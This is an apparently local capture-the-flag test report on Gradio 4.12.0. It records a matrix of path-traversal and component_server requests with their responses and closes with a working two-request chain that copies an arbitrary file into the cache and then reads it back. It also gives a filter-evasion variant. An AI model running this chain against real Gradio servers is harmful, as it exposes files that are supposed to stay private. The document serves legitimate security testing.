# Route matrix, gradio 4.12.0 file read (local reproduction)

## Conditions

- Target: local container `ctf-gradio-local`, `http://127.0.0.1:7860`, image `ctf-gradio-old:latest`.
- App: `gr.Interface(fn=echo, inputs=textbox, outputs=textbox)` with a Markdown header. The reachable dependency is `api_name` `predict` at `fn_index` 0.
- `/flag` sits in the container root. Its value here is the local test string `flag{local_test_flag}`. This document is LOCAL ONLY. No production flag value appears in it.
- Every request came from this host through `http.client` on a fresh connection, no proxy, no cookie, no login. Paths were sent raw, so no client-side normalization ran before the server saw them.
- Read-only in the sense that no source file, database or app state was modified, no `docker restart` and no new container. Two side effects are disclosed. `POST /queue/join` enqueued a job that ran the app's own echo function on the string `/flag`, and it wrote nothing. `POST /component_server` with `move_resource_to_block_cache` made the server copy `/flag` into its own cache directory at `/tmp/gradio/<sha1>/flag`. That copy is the primitive under test, so it is the point of the exercise, but it is a write inside the container and I am not calling it read-only.
- 77 requests: 72 answered, 5 not run because the container was killed mid-matrix (see Gap).

## Method

- Routes enumerated from the installed source, copied to `work/src/gradio/` (`routes.py`, `blocks.py`, `utils.py`, `route_utils.py`). The source is the ground truth for what each endpoint can reach.
- Probe scripts: `work/routes_probe.py` (round 1, variants 1 to 8 plus extras), `work/routes_probe2.py` (round 2, the second step of the chain, `/proc`-mediated copies, remaining encodings).
- Raw output, one JSON object per request with status, headers of interest and body head: `work/routes_raw.jsonl`, `work/routes_raw2.jsonl`.
- PASS means the response body contains `flag{`. FAIL means it does not. N/R means the container died before the request was answered.

## The gate that has to be beaten

`routes.py:432`:

```python
abs_path = utils.abspath(path_or_url)
in_blocklist = any(utils.is_in_or_equal(abs_path, blocked_path)
                   for blocked_path in blocks.blocked_paths)
is_dir = abs_path.is_dir()
if in_blocklist or is_dir:
    raise HTTPException(403, f"File not allowed: {path_or_url}.")
created_by_app = str(abs_path) in set().union(*blocks.temp_file_sets)
in_allowlist = any(utils.is_in_or_equal(abs_path, allowed_path)
                   for allowed_path in blocks.allowed_paths)
was_uploaded = utils.is_in_or_equal(abs_path, app.uploaded_file_dir)
is_cached_example = utils.is_in_or_equal(abs_path, utils.abspath(utils.get_cache_folder()))
if not (created_by_app or in_allowlist or was_uploaded or is_cached_example):
    raise HTTPException(403, f"File not allowed: {path_or_url}.")
```

Two consequences, both confirmed by the matrix:

1. `blocked_paths` is empty in this app (`/config` returns `blocked_paths: null`, and `launch()` sets `blocks.blocked_paths = []`). The blocklist is not the gate. The gate is the four-way allowlist, so the CVE-2024-1561 pattern of dodging the blocklist is already closed in 4.12.0.
2. Traversal dies at canonicalization. `utils.abspath` calls `Path.resolve()` on a relative path, so `../../../../flag` becomes `/flag` before any check runs. `/flag` is not in the temp file sets, not under `allowed_paths`, not under the upload dir, and not under `/tmp/gradio`. Every traversal row returns the allowlist 403. The 403 text is identical for the blocklist and the allowlist, so a client cannot tell which one refused.

One theoretical gap remains in `/file=`, and it is not reachable read-only. `utils.abspath` returns an absolute path unchanged without resolving it, and `is_in_or_equal` is a lexical `relative_to`. A path string of the form `/tmp/gradio/<x>` that is a symlink to `/flag` would pass `is_cached_example` and then be served with the symlink followed. Nothing in this app creates such a link (`save_file_to_cache` uses `shutil.copy2`, not a link), and creating one needs a write. Recorded as a hypothesis, not a finding.

## Matrix

| id | request | status | body, first 200 B | verdict |
|---|---|---|---|---|
| 1-baseline-abs | `GET /file=/flag` | 403 | `{"detail":"File not allowed: /flag."}` | FAIL |
| 1b-baseline-head | `HEAD /file=/flag` | 403 | `` | FAIL |
| 1c-double-slash | `GET /file=//flag` | 403 | `{"detail":"File not allowed: //flag."}` | FAIL |
| 1d-triple-slash | `GET /file=///flag` | 403 | `{"detail":"File not allowed: ///flag."}` | FAIL |
| 2a-dotdot-raw | `GET /file=../../../../flag` | 403 | `{"detail":"File not allowed: ../../../../flag."}` | FAIL |
| 2b-dotdot-pct2e | `GET /file=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fflag` | 403 | `{"detail":"File not allowed: ../../../../flag."}` | FAIL |
| 2c-dotdot-mixed | `GET /file=..%2f..%2f..%2f..%2fflag` | 403 | `{"detail":"File not allowed: ../../../../flag."}` | FAIL |
| 2d-dotdot-double-enc | `GET /file=..%252f..%252f..%252f..%252fflag` | 403 | `{"detail":"File not allowed: ..%2f..%2f..%2f..%2fflag."}` | FAIL |
| 2e-dotdot-pct2e-only | `GET /file=%2e%2e/%2e%2e/%2e%2e/%2e%2e/flag` | 403 | `{"detail":"File not allowed: ../../../../flag."}` | FAIL |
| 2f-dotdot-many | `GET /file=../../../../../../../../../../../../flag` | 403 | `{"detail":"File not allowed: ../../../../../../../../../../../../flag."}` | FAIL |
| 2g-dotdot-from-cwd | `GET /file=/home/gradio/../../flag` | 403 | `{"detail":"File not allowed: /home/gradio/../../flag."}` | FAIL |
| 2h-dotdot-cache | `GET /file=/tmp/gradio/../../flag` | 403 | `{"detail":"File not allowed: /tmp/gradio/../../flag."}` | FAIL |
| 3a-proc-self-root | `GET /file=/proc/self/root/flag` | 403 | `{"detail":"File not allowed: /proc/self/root/flag."}` | FAIL |
| 3b-proc-self-root-nested | `GET /file=/proc/self/root/proc/self/root/flag` | 403 | `{"detail":"File not allowed: /proc/self/root/proc/self/root/flag."}` | FAIL |
| 3c-proc-self-root-dotdot | `GET /file=/proc/self/root/../flag` | 403 | `{"detail":"File not allowed: /proc/self/root/../flag."}` | FAIL |
| 4a-proc-self-cwd | `GET /file=/proc/self/cwd/../../flag` | 403 | `{"detail":"File not allowed: /proc/self/cwd/../../flag."}` | FAIL |
| 4b-proc-self-cwd-flag | `GET /file=/proc/self/cwd/../flag` | 403 | `{"detail":"File not allowed: /proc/self/cwd/../flag."}` | FAIL |
| 4c-proc-self-cwd-abs | `GET /file=/proc/self/cwd/../../../../flag` | 403 | `{"detail":"File not allowed: /proc/self/cwd/../../../../flag."}` | FAIL |
| 5a-static-dotdot | `GET /static/../flag` | 403 | `{"detail":"Forbidden"}` | FAIL |
| 5b-static-pct2e | `GET /static/%2e%2e/flag` | 403 | `{"detail":"Forbidden"}` | FAIL |
| 5c-static-dotdot-deep | `GET /static/../../../../flag` | 403 | `{"detail":"Forbidden"}` | FAIL |
| 5d-assets-dotdot | `GET /assets/../flag` | 403 | `{"detail":"Forbidden"}` | FAIL |
| 6-read_from_cache | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"read_from_cache","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| 6-save_flagged | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"save_flagged","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| 6-preprocess | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"preprocess","data":"/flag"}` | 200 | `"/flag"` | FAIL |
| 6-postprocess | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"postprocess","data":"/flag"}` | 200 | `"/flag"` | FAIL |
| 6-as_example | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"as_example","data":"/flag"}` | 200 | `"/flag"` | FAIL |
| 6-download_files | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"download_files","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| 6-move_resource_to_block_cache | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":"/flag"}` | 200 | `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"` | FAIL |
| 6-bogus_fn_name_xyz | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"bogus_fn_name_xyz","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| 6-temp_files | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"temp_files","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| 6-__class__ | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"__class__","data":"/flag"}` | 200 | `{"_constructor_args":[{"value":"/flag"},{"label":null,"info":null,"every":null,"show_label":null,"container":true,"scale":null,"min_width":160,"interactive":null,"visible":true,"elem_id":null,"elem_cl...` | FAIL |
| 7a-list-data | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":["/flag"]}` | 500 | `Internal Server Error` | FAIL |
| 7b-dict-data | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":{"path":"/flag"}}` | 500 | `Internal Server Error` | FAIL |
| 7c-null-data | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":null}` | 200 | `null` | FAIL |
| 7d-int-data | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":1}` | 500 | `Internal Server Error` | FAIL |
| 8a-run-predict | `POST /run/predict  body={"data":["/flag"],"fn_index":0,"session_hash":"bbbbbbbbbbb"}` | 200 | `{"data":["/flag"],"is_generating":false,"duration":0.13048362731933594,"average_duration":0.13048362731933594}` | FAIL |
| 8b-run-api-predict | `POST /api/predict  body={"data":["/flag"],"fn_index":0,"session_hash":"bbbbbbbbbbb"}` | 200 | `{"data":["/flag"],"is_generating":false,"duration":0.004804134368896484,"average_duration":0.06764388084411621}` | FAIL |
| 8c-queue-join | `POST /queue/join  body={"data":["/flag"],"fn_index":0,"session_hash":"ccccccccccc","event_data":null,"trigger_id":null}` | 200 | `{"event_id":"d92d8f6eb0194eb4825c83ceade2f212"}` | FAIL |
| 8d-queue-join-bad-api | `POST /queue/join  body={"data":["/flag"],"fn_index":99,"session_hash":"ccccccccccc"}` | 500 | `Internal Server Error` | FAIL |
| x1-nullbyte | `GET /file=/flag%00.txt` | 403 | `{"detail":"File not allowed: /flag\u0000.txt."}` | FAIL |
| x2-encoded-slash-abs | `GET /file=%2fflag` | 403 | `{"detail":"File not allowed: /flag."}` | FAIL |
| x3-file-deprecated | `GET /file//flag` | 403 | `{"detail":"File not allowed: /flag."}` | FAIL |
| x4-custom-component | `GET /custom_component/deadbeef/1/x` | 404 | `{"detail":"Component not found."}` | FAIL |
| x5-run-bad-api | `POST /run/nope  body={"data":["/flag"],"fn_index":0,"session_hash":"ddddddddddd"}` | 200 | `{"data":["/flag"],"is_generating":false,"duration":0.0018284320831298828,"average_duration":0.04093116521835327}` | FAIL |
| x6-cs-bad-component | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":9999,"fn_name":"move_resource_to_block_cache","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| R1-cached-read | `GET /file=/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag` | 200 | `flag{local_test_flag}\n` | PASS |
| R1b-cached-range | `GET /file=/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag` | 200 | `flag{local_test_flag}\n` | PASS |
| R1c-cached-deprecated-route | `GET /file/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag` | 403 | `{"detail":"File not allowed: tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag."}` | FAIL |
| R2-cs-proc-root | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":"/proc/self/root/flag"}` | 200 | `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"` | FAIL |
| R2b-cs-proc-cwd | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":"/proc/self/cwd/../../flag"}` | 200 | `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"` | FAIL |
| R2c-cs-proc-dotdot | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":"/proc/self/root/../flag"}` | 200 | `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"` | FAIL |
| R2d-cs-fd | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"move_resource_to_block_cache","data":"/proc/self/fd/0"}` | 200 | `"/tmp/gradio/da39a3ee5e6b4b0d3255bfef95601890afd80709/0"` | FAIL |
| R3-cs-component-3 | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":3,"fn_name":"move_resource_to_block_cache","data":"/flag"}` | 200 | `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"` | FAIL |
| R3b-cs-component-2 | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":2,"fn_name":"move_resource_to_block_cache","data":"/flag"}` | 200 | `"/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag"` | FAIL |
| R3c-cs-component-0 | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":0,"fn_name":"move_resource_to_block_cache","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| R4-get_block_name | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"get_block_name","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| R4-api_info | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"api_info","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| R4-temp_files | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"temp_files","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| R4-__init__ | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"__init__","data":"/flag"}` | 200 | `null` | FAIL |
| R4-__getattribute__ | `POST /component_server  body={"session_hash":"aaaaaaaaaaa","component_id":1,"fn_name":"__getattribute__","data":"/flag"}` | 500 | `Internal Server Error` | FAIL |
| R5a-backslash | `GET /file=..%5c..%5c..%5c..%5cflag` | 403 | `{"detail":"File not allowed: ..\\..\\..\\..\\flag."}` | FAIL |
| R5b-uppercase-pct | `GET /file=..%2F..%2F..%2F..%2Fflag` | 403 | `{"detail":"File not allowed: ../../../../flag."}` | FAIL |
| R5c-dotdot-in-cache-prefix | `GET /file=/tmp/gradio/%2e%2e/%2e%2e/flag` | 403 | `{"detail":"File not allowed: /tmp/gradio/../../flag."}` | FAIL |
| R5d-dotdot-in-cache-prefix-raw | `GET /file=/tmp/gradio/../../flag` | 403 | `{"detail":"File not allowed: /tmp/gradio/../../flag."}` | FAIL |
| R5e-trailing-dot | `GET /file=/flag/.` | 403 | `{"detail":"File not allowed: /flag/.."}` | FAIL |
| R5f-trailing-slash | `GET /file=/flag/` | 403 | `{"detail":"File not allowed: /flag/."}` | FAIL |
| R5g-query | `GET /file=/flag?x=1` | 403 | `{"detail":"File not allowed: /flag."}` | FAIL |
| R5h-tilde | `GET /file=~/../../flag` | 403 | `{"detail":"File not allowed: ~/../../flag."}` | FAIL |
| R5i-file-url | `GET /file=file:///flag` | 403 | `{"detail":"File not allowed: file:///flag."}` | FAIL |
| R5j-uppercase-flag | `GET /file=/FLAG` | 403 | `{"detail":"File not allowed: /FLAG."}` | FAIL |
| R6a-proxy | `GET /proxy=/flag` | 400 | `{"detail":"This URL cannot be proxied."}` | FAIL |
| R6b-info | `GET /info` | ERR | `Remote end closed connection without response` | N/R |
| R6c-queue-status | `GET /queue/status` | ERR | `[Errno 54] Connection reset by peer` | N/R |
| R6d-file-deprecated-traversal | `GET /file/../../../../flag` | ERR | `[Errno 54] Connection reset by peer` | N/R |
| R6e-static-abs | `GET /static//flag` | ERR | `[Errno 54] Connection reset by peer` | N/R |
| R6f-custom-component-traversal | `GET /custom_component/%2e%2e/1/x` | ERR | `[Errno 54] Connection reset by peer` | N/R |

Two notes on reading the table.

- Rows whose body is a path under `/tmp/gradio/` (`6-move_resource_to_block_cache`, `R2*`, `R3*`) are step 1 of the chain and are marked FAIL on purpose, because the body does not contain the flag. They are what makes the two PASS rows possible.
- The trailing period in a 403 detail belongs to the message, not to the path. `/file=/flag/.` renders as `File not allowed: /flag/..` and `/file=/flag/` renders as `/flag/.`.

## Per variant

### (1) Baseline, `GET /file=/flag`

403 `File not allowed: /flag.` The negative control for everything below. `//flag`, `///flag` and `%2fflag` all normalize to the same refusal, and `HEAD` returns 403 with an empty body.

### (2) Traversal, raw and encoded

Every form fails: `../../../../flag`, `%2e%2e%2f`, `..%2f`, `%2e%2e/`, twelve levels, and the double-encoded `..%252f` (which arrives as the literal string `..%2f..%2f..%2f..%2fflag`). FastAPI decodes the path parameter once, then `abspath` resolves it, so the encoding never survives to the check. Backslash traversal (`..%5c`) fails for the same reason on Linux. Adding the `/tmp/gradio` prefix before the traversal also fails, because `relative_to` rejects a result that still contains `..`.

### (3) `/proc/self/root/flag`

403. Absolute paths are not resolved by `abspath`, so this one never reaches `/flag` lexically, and it is not under any allowlisted root. The nested form `/proc/self/root/proc/self/root/flag` and `/proc/self/root/../flag` fail the same way.

### (4) `/proc/self/cwd/../../flag`

403, same reason. `/proc/self/cwd` is a symlink to `/home/gradio` and `abspath` does not follow it for an absolute input, so the string stays outside every allowlisted root.

### (5) `/static/../flag` and `/static/%2e%2e/flag`

403 `Forbidden` from `safe_join` (`routes.py:844`), which runs `posixpath.normpath` and refuses any result starting with `..`. `/static/../../../../flag` and `/assets/../flag` fail identically. This route never reaches `/file=`'s handler.

### (6) `POST /component_server`, fn_name sweep

`component_server` (`routes.py:692`) does `getattr(block, body.fn_name)` with no allowlist and then `return fn(body.data)`. The fn name is attacker-chosen and the block is picked by index.

| fn_name | status | body | reading |
|---|---|---|---|
| `move_resource_to_block_cache` | 200 | `"/tmp/gradio/9023c110.../flag"` | WORKS. Copies the file into the cache and registers it in `temp_files`. This is the only one that reads. |
| `preprocess` | 200 | `"/flag"` | Textbox preprocess returns the payload unchanged. No read. |
| `postprocess` | 200 | `"/flag"` | Returns the payload unchanged. No read. |
| `as_example` | 200 | `"/flag"` | `Component.as_example` returns `input_data`. No read. |
| `read_from_cache` | 500 | `Internal Server Error` | Method does not exist in 4.12.0. |
| `save_flagged` | 500 | `Internal Server Error` | Method does not exist in 4.12.0. |
| `download_files` | 500 | `Internal Server Error` | Method does not exist in 4.12.0. |
| `bogus_fn_name_xyz` | 500 | `Internal Server Error` | See the error-text note below. |
| `temp_files` | 500 | `Internal Server Error` | Attribute exists but is a `set`, so the call raises `TypeError: 'set' object is not callable`. |
| `__class__` | 200 | 917 B of `{"_constructor_args":[{"value":"/flag"},{"label":null,...` | Instantiates the class. Leaks the component config, not the flag. |

Error text. The HTTP body for every 500 is the flat string `Internal Server Error`. The real exception goes to the server log only, and it does not carry a method list:

```
AttributeError: 'Textbox' object has no attribute 'bogus_fn_name_xyz'
```

Python 3.11 adds no "did you mean" suggestions for `getattr`, so the bogus-name probe leaks nothing to the client. That answers the question in the brief: no method list leak.

Two behavioural notes from this sweep. `component_id` accepts any index into `get_blocks().blocks`, and both the markdown header (id 3) and the output textbox (id 2) serve the same copy, so the primitive is not tied to one component. `component_id: 9999` gives a 500, not a crash of the worker.

### (7) `component_server` with the wrong data type

`move_resource_to_block_cache` with a list, a dict, an int, or null. All 500 except null. `None` returns 200 `null`, because the method's first branch is `if url_or_file_path is None: return None`. The others die in `client_utils.is_http_url_like` before any filesystem call: `AttributeError: 'list' object has no attribute 'startswith'`, same for `dict` and `int`. No type confusion, no crash loop, no partial read.

### (8) `/run/predict` and `/queue/join`

- `POST /run/predict` with `data: ["/flag"]` returns 200 and echoes `/flag`. The echo function does nothing with its input, so this is not a read.
- `POST /api/predict` is the same route with the prefix stripped, 200.
- `POST /run/nope` also returns 200. `infer_fn_index` (`route_utils.py:140`) only looks up the api name when `body.fn_index` is null, so any path under `/run/` plus an explicit `fn_index` reaches the same function. Worth knowing for the write-up: `api_name` is not validated in this version.
- `POST /queue/join` returns 200 `{"event_id":"..."}` and enqueues the job. The job then runs the echo function. No file access.

### Extras

- `/file=` with a null byte returns 403, not 500, because the allowlist refuses before `Path.exists()`.
- `/file=~/../../flag` and `/file=file:///flag` both 403. `abspath` does not expand `~`, and `file://` is not an http URL so it is treated as a relative path.
- `/proxy=/flag` returns 400 `This URL cannot be proxied.` because `blocks.proxy_urls` is empty.
- `/custom_component/deadbeef/1/x` returns 404 `Component not found.`

## The one chain that reads `/flag`

Two requests, both recorded above.

1. `POST /component_server` with `fn_name: move_resource_to_block_cache` and `data: "/flag"`. The method calls `utils.abspath`, sees the path is not inside `GRADIO_CACHE`, and calls `processing_utils.save_file_to_cache`. That copies the file into `/tmp/gradio/<sha1 of contents>/flag` and adds the path to the block's `temp_files`. It returns the path in the response body. Note that `blocks.py:257` has the same `is_in_or_equal` check as the route, but it only decides copy versus return-as-is. It never refuses.
2. `GET /file=/tmp/gradio/9023c1109feba5538aaa4e769e461c4ae9071dfb/flag` returns 200 with `flag{local_test_flag}`.

Proof the copy is `/flag` and not a coincidence: `sha1(b"flag{local_test_flag}\n")` is `9023c1109feba5538aaa4e769e461c4ae9071dfb`, exactly the cache directory name, and the cache file is a byte copy.

Negative control: `GET /file=/flag` on the same running app is 403. The only thing that changed between the two GETs is that the file now sits under `/tmp/gradio` and its path is in `temp_files`, which is what flips `created_by_app` and `is_cached_example` to true. The read is unlocked by the copy, not by the path syntax.

WAF note: the same copy works with `data: "/proc/self/root/flag"` and `data: "/proc/self/cwd/../../flag"`, and neither request body contains the literal string `/flag` at the start of a path component. Use that variant when a filter looks for `/flag`.

## Gap

The container was killed from outside this lane at 11:35:32 UTC while round 2 was running:

```
container kill ... signal=9
container die ... exitCode=137
```

Five extras were therefore never answered and are marked N/R, not FAIL: `GET /info`, `GET /queue/status`, `GET /file/../../../../flag` (deprecated alias), `GET /static//flag`, `GET /custom_component/%2e%2e/1/x`. None of them is a required variant, and none can read `/flag` from the source: `/info` returns `api_info()`, `/queue/status` returns queue depth, and the other three hit the same `abspath` plus allowlist or `safe_join` gate already proven above. I did not restart the container or start a new one, per the brief. `ctf-gradio-local` now shows as `Created` and not started, and port 7860 is held by an unrelated local mock for another challenge, so these five need a live instance before they can be observed. Re-run `work/routes_probe2.py <port>` against one.

## Payloads

- `payloads/component_server_copy_flag.json` step 1, copies `/flag` into the cache.
- `payloads/component_server_copy_proc.json` step 1 without the literal `/flag` path component, same effect.
- Step 2 is the plain `GET /file=<path returned in step 1>`.
